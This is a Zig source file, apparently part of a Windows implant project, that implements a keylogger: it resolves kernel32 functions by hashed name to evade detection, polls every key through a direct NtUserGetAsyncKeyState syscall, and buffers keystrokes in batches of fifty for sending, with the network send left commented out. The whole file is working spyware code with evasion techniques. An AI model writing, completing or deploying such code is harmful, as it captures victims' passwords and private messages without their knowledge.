const std = @import("std");
const root = @import("../root.zig");
const syscalls = root.core.syscalls;
const dbg = root.common.dbg;
const windows = root.common.windows;

pub fn startKeylogger(allocator: std.mem.Allocator, duration_secs: u32) !void {
    var buffer = std.ArrayList(u8).empty;
    defer buffer.deinit(allocator);

    const start_time = root.api.resolver.resolveAPI(root.api.resolver.H_KERNEL32, root.api.resolver.additiveHash("GetTickCount64"));
    const pGetTickCount64: *const fn () callconv(root.common.WINAPI) u64 = @ptrCast(start_time orelse return error.MissingAPI);
    
    const start_tick = pGetTickCount64();
    const duration_ms = @as(u64, duration_secs) * 1000;

    var last_state = [_]usize{0} ** 256;

    while (pGetTickCount64() - start_tick < duration_ms) {
        var i: i32 = 8; // Skip mouse buttons
        while (i < 256) : (i += 1) {
            const state = syscalls.NtUserGetAsyncKeyState(i);
            const is_pressed = (state & 0x8000) != 0;
            
            if (is_pressed and last_state[@as(usize, @intCast(i))] == 0) {
                // Key just pressed
                try buffer.append(allocator, @as(u8, @intCast(i))); // Simplistic mapping for PoC
                dbg("Key pressed: {d}", .{i});
            }
            last_state[@as(usize, @intCast(i))] = if (is_pressed) 1 else 0;
        }

        if (buffer.items.len >= 50) {
            dbg("Batch reached. Sending {d} keys.", .{buffer.items.len});
            // network.send(buffer.items);
            buffer.clearRetainingCapacity();
        }
        
        // Sleep to prevent high CPU
        const pSleep: *const fn (u32) callconv(root.common.WINAPI) void = @ptrCast(root.api.resolver.resolveAPI(root.api.resolver.H_KERNEL32, root.api.resolver.additiveHash("Sleep")) orelse return error.MissingAPI);
        pSleep(10);
    }
}
